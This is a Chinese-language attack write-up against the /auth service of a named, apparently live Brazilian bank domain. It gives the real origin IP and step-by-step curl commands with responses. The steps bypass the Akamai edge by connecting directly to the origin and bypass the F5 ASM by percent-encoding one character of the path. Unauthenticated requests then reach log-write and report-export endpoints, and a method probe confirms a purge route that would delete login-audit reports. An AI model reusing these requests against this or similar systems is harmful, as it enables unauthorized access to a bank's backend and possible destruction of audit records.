# bcpamat /auth：匿名日志写入 + 报表导出接口（F5 单字符编码绕过）

## 前置条件
- 目标 `/auth` 为独立 Spring Boot 应用（响应头含 `traceresponse`、`x-frame-options: DENY`）；与 `/vendas`、`/desmaterializacao` 不是同一 pod。
- 零 Cookie / 零 Authorization / 零 referer。
- 能直连源站 IP（本例 `200.155.84.122`），用 `--resolve` 钉住 SNI，绕过 Akamai 边缘。
- 路径段任一字符做单字符 `%XX` 编码以绕过源站 F5 BIG-IP ASM。
- `curl -sk --noproxy '*'`，避免本机代理/fake-ip 造成假 200。

## 步骤 1：零鉴权日志写入（POST /auth/log/gravar）
```
POST /auth/log/gravar HTTP/2
Host: bcpamat.bradescard.com.br
Content-Type: application/json

{"marca":"ARTEX-probe","nivel":"INFO","origem":"worker"}
```
```
HTTP/2 200
content-length: 0
x-frame-options: DENY
traceresponse: 00-...
```
旁证（actuator metrics）：`/auth/actuator/metrics/http.server.requests?tag=uri:/log/gravar&tag=status:200` 显示该路由历史 POST `status:200` 六位数计数、`outcome=SUCCESS`，说明 200/0B 是常态成功分支而非兜底。

## 步骤 2：字面路径的基线（两层边缘）
```
GET /auth/relatorio/extrair  （经 Akamai）
→ HTTP/2 403 411B  <TITLE>Access Denied</TITLE>  akamai-grn: ...
```
```
curl --resolve bcpamat.bradescard.com.br:443:200.155.84.122 \
     'https://bcpamat.bradescard.com.br/auth/relatorio/extrair'
→ HTTP/1.1 403 170B  Server: BigIP  「Request Denied」（源站 F5 ASM）
```

## 步骤 3：单字符编码 + 直连源站（绕过）
```
curl -sk --noproxy '*' --resolve bcpamat.bradescard.com.br:443:<ORIGIN_IP> -i \
  'https://bcpamat.bradescard.com.br/auth/r%65latorio/extrair'     # e=%65
→ HTTP/1.1 201  content-length: 0
curl -sk --noproxy '*' --resolve bcpamat.bradescard.com.br:443:<ORIGIN_IP> -i \
  'https://bcpamat.bradescard.com.br/auth/relat%6Frio/extrair'     # o=%6F
→ HTTP/1.1 201  content-length: 0
```
201 正是该端点 OpenAPI 声明的唯一成功码；`/auth/actuator/metrics/http.server.requests?tag=uri:/relatorio/extrair&tag=status:201` 回 `COUNT=26`、`method=[GET]`、`outcome=[SUCCESS]`，与实测一致。

## 步骤 4：同族清除路由的方法探测（不要真的触发）
```
POST /auth/relatorio/%65xpurgoRelatorioLogin   （编码 + 直连源站）
→ HTTP/1.1 400 89B {"error":[{"code":"400 BAD_REQUEST","message":"Request method 'POST' is not supported"}]}
```
说明 handler 已注册、仅支持 GET、零鉴权可达；metrics 历史 GET `status:200 COUNT=2`。因该操作会清除生产登录审计报表，本轮只做方法探测，未发 GET。

## 判据
1. 基线：字面路径返回固定长度边缘拦截页（Akamai 403/411B 或 F5 403/170B）。
2. 编码变体返回 **201 + 0 字节**，且状态码等于 OpenAPI 声明的成功码。
3. actuator metrics 同一 `uri`+`status` 计数非零、`outcome=SUCCESS`。
4. 编码必须是单字符 `%XX` 且**直连源站**；只编码不直连仍会撞 Akamai。

## 诚实界定
201 响应体为 0 字节、无 `Location`/`Content-Disposition`，本次未取到导出文件内容；结论限定为“匿名请求真正进入后端导出 handler 并返回其成功码”，不外推为“已拿到报表数据”。

## 失败原因
- 仍 411B「Access Denied」：没绕边缘，缺 `--resolve` 到源站。
- 仍 170B「Request Denied」：编码位被 ASM 规则覆盖，换另一字符位置。
- 404/405：路径/方法错，或打到了别的 pod。
- 200 + HTML：前端/CDN 回落，不是后端 handler。
- 假 200/假 500：本机代理未禁用。